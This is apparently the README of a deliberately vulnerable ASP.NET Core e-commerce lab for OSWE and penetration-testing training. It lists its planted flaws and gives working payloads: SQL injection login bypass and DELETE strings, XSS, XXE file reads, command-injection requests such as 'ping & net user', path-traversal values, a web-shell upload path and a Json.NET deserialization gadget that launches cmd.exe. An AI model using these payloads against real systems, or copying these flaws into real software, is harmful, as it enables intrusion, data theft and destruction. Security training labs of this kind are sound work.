# VulnerableShop - Intentionally Vulnerable .NET Application

## ⚠️ WARNING ⚠️
**This application is INTENTIONALLY VULNERABLE and designed for educational purposes only. DO NOT deploy this application to any production environment or expose it to the internet. Use only in isolated, controlled environments for security testing and training.**

## Purpose
VulnerableShop is a comprehensive vulnerable web application built with ASP.NET Core 7.0, designed specifically for OSWE (Offensive Security Web Expert) exam preparation and web application penetration testing practice.

## Features
- Full e-commerce functionality (products, cart, checkout, admin panel)
- RESTful API endpoints
- User authentication and session management
- File upload/download capabilities
- Admin panel with system management features
- Search and filtering functionality
- Payment processing simulation
- Order management system

## Architecture
```
VulnerableShop/
├── VulnerableShop.Core/       # Core business logic and models
│   ├── Models/               # Entity models
│   ├── Services/             # Authentication, crypto, session services
│   └── Utilities/            # Serialization helpers
├── VulnerableShop.Data/       # Data access layer
│   └── ApplicationDbContext.cs
└── VulnerableShop.Web/        # Web application
    ├── Controllers/          # MVC controllers
    ├── Controllers/Api/      # API controllers
    ├── Views/               # Razor views
    └── wwwroot/             # Static files
```

## Vulnerabilities Included

### 1. SQL Injection
- **Login bypass**: `/Account/Login` - Use `' OR '1'='1' --` in username
- **Search injection**: `/api/product/search?q=' OR 1=1--`
- **Order by injection**: `/api/product/list?sortBy=Price;DELETE FROM Users--`
- **Union-based**: `/Product/Details?id=1 UNION SELECT password FROM Users`

### 2. Cross-Site Scripting (XSS)
- **Reflected XSS**: `/Home/Search?q=<script>alert(1)</script>`
- **Stored XSS**: Product reviews, user profiles
- **DOM-based XSS**: Product page manipulates `window.location.hash`

### 3. Insecure Deserialization
- **Binary formatter**: `/api/product/import/binary`
- **JSON TypeNameHandling**: POST to `/api/user/update` with `$type` property

### 4. XML External Entity (XXE)
- **File disclosure**: `/api/product/import/xml`
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
<product><name>&xxe;</name></product>
```

### 5. Command Injection
- **Admin diagnostics**: `/api/admin/diagnostics?command=ping 8.8.8.8 & whoami`
- **Backup feature**: `/api/admin/backup?path=../../etc/passwd`

### 6. Path Traversal
- **File download**: `/api/admin/download?file=../../../Windows/System32/drivers/etc/hosts`
- **File upload**: Upload to `../../wwwroot/shell.aspx`

### 7. Authentication & Authorization
- **Authentication bypass**: SQL injection in login
- **Privilege escalation**: Mass assignment `IsAdmin=true` during registration
- **IDOR**: Access any user's orders `/api/order/123`
- **Weak passwords**: Plain text storage, no complexity requirements

### 8. Business Logic Flaws
- **Price manipulation**: Client-controlled prices in cart
- **Race conditions**: Multiple coupon redemptions
- **Negative quantities**: Order with quantity=-1 for refunds

### 9. Session Management
- **Session fixation**: Accept any session ID
- **Predictable tokens**: MD5(timestamp + counter)
- **No HttpOnly flag**: XSS can steal session cookies

### 10. Cryptographic Issues
- **Weak algorithms**: MD5, SHA1, DES
- **Hardcoded keys**: Check `appsettings.json` and `CryptoService.cs`
- **ECB mode**: Pattern-preserving encryption

## Setup Instructions

### Prerequisites
- .NET 7.0 SDK
- SQL Server (LocalDB or full instance)
- Visual Studio 2022 or VS Code

### Installation
```bash
# Clone the repository
git clone <repository-url>
cd VulnerableShop

# Restore packages
dotnet restore

# Update database
cd VulnerableShop.Web
dotnet ef database update

# Run the application
dotnet run
```

### Default Credentials
- **Admin**: admin / admin123
- **User**: testuser / password123

## Exploitation Examples

### SQL Injection - Authentication Bypass
```
Username: admin' --
Password: anything
```

### Command Injection
```bash
curl -X POST http://localhost:5000/api/admin/diagnostics \
  -H "Content-Type: application/json" \
  -d '{"command":"ping 127.0.0.1 & net user"}'
```

### Insecure Deserialization
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList",
    "$values": ["cmd.exe", "/c calc.exe"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System"
  }
}
```

### XXE Attack
```xml
<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY file SYSTEM "file:///C:/Users/Administrator/Desktop/flag.txt">
]>
<product>
  <name>&file;</name>
</product>
```

## Security Testing Checklist

- [ ] Test all input fields for SQL injection
- [ ] Check for XSS in search, reviews, and profile fields
- [ ] Attempt authentication bypass techniques
- [ ] Test file upload restrictions
- [ ] Check for path traversal in file operations
- [ ] Test business logic (negative values, race conditions)
- [ ] Attempt privilege escalation via mass assignment
- [ ] Check for IDOR on all entity endpoints
- [ ] Test deserialization endpoints with malicious payloads
- [ ] Attempt XXE attacks on XML processing endpoints
- [ ] Check session management vulnerabilities
- [ ] Test for command injection in admin features
- [ ] Check for sensitive data in responses and logs
- [ ] Test CSRF protections (or lack thereof)
- [ ] Check for weak cryptography usage

## Learning Resources

### OWASP Top 10 Coverage
- A01:2021 – Broken Access Control ✓
- A02:2021 – Cryptographic Failures ✓
- A03:2021 – Injection ✓
- A04:2021 – Insecure Design ✓
- A05:2021 – Security Misconfiguration ✓
- A06:2021 – Vulnerable and Outdated Components ✓
- A07:2021 – Identification and Authentication Failures ✓
- A08:2021 – Software and Data Integrity Failures ✓
- A09:2021 – Security Logging and Monitoring Failures ✓
- A10:2021 – Server-Side Request Forgery ✓

### Recommended Tools
- **Burp Suite Pro**: Comprehensive web testing
- **SQLMap**: Automated SQL injection
- **OWASP ZAP**: Web application scanner
- **Postman**: API testing
- **dnSpy**: .NET decompilation
- **ysoserial.net**: .NET deserialization payloads

## Additional Notes

### Database
The application uses Entity Framework Core with SQL Server. The database is automatically created and seeded on first run.

### Logging
All SQL queries and sensitive operations are logged to console. Check the console output for:
- Executed SQL queries
- Authentication attempts
- File operations
- Session management

### API Documentation
API endpoints are available at:
- Products: `/api/product/*`
- Users: `/api/user/*`
- Orders: `/api/order/*`
- Admin: `/api/admin/*`
- Search: `/api/search/*`

## Disclaimer
This application contains numerous security vulnerabilities by design. It should only be used for:
- Security training and education
- OSWE exam preparation
- Penetration testing practice in isolated environments
- Security awareness demonstrations

**Never deploy this application to production or expose it to the internet!**

## License
Educational use only. Not for commercial distribution.

---

**Created for OSWE practice and web application security education.**